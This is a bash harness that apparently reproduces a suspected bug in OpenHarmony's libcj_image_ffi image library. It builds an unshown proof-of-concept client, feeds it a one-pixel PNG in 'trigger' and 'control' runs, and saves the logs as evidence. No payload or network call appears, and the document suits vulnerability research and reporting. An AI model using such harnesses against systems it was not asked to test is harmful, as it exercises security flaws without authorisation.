#!/bin/bash
set -u
OH=/home/beichen/oh
OUT=$OH/out/x86_64_virt
SYS=$OUT/obj/third_party/musl
LLVM=$OH/prebuilts/clang/ohos/linux-x86_64/llvm
HERE=$(cd "$(dirname "$0")" && pwd)
WORK=${WORK:-/home/beichen/wt_rt/image_cj_props}
EVIDENCE=${EVIDENCE:-$HERE/evidence}
mkdir -p "$WORK" "$EVIDENCE"

CXX="$LLVM/bin/clang++"
FLAGS="--target=x86_64-linux-ohos --sysroot=$SYS -O1 -g -D__MUSL__"
echo "[1/2] compile client"
$CXX $FLAGS -o "$WORK/poc_image_cj" "$HERE/client.cpp" -ldl || exit 1
echo "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==" \
    | base64 -d > "$WORK/tiny.png"

LIBDIRS="$WORK:$SYS/usr/lib/x86_64-linux-ohos:$LLVM/lib/x86_64-linux-ohos"
LIBDIRS+=":$LLVM/lib/clang/15.0.4/lib/x86_64-linux-ohos"
for d in $(find "$OUT" -type f -name "*.so" -not -path "*/lib.unstripped/*" -printf "%h\n" 2>/dev/null | sort -u); do
    LIBDIRS+=":$d"
done
LIB="$OUT/multimedia/image_framework/libcj_image_ffi.z.so"
cd "$WORK" || exit 1
"$SYS/usr/lib/x86_64-linux-ohos/libc.so" --library-path "$LIBDIRS" \
    "$WORK/poc_image_cj" "$LIB" "$WORK/tiny.png" trigger > "$EVIDENCE/trigger.log" 2>&1
echo "trigger_exit=$?" >> "$EVIDENCE/trigger.log"
"$SYS/usr/lib/x86_64-linux-ohos/libc.so" --library-path "$LIBDIRS" \
    "$WORK/poc_image_cj" "$LIB" "$WORK/tiny.png" control > "$EVIDENCE/control.log" 2>&1
echo "control_exit=$?" >> "$EVIDENCE/control.log"
echo "=== trigger"; grep -v "HiLogAdapter_init" "$EVIDENCE/trigger.log" | tail -8
echo "=== control"; grep -v "HiLogAdapter_init" "$EVIDENCE/control.log" | tail -8
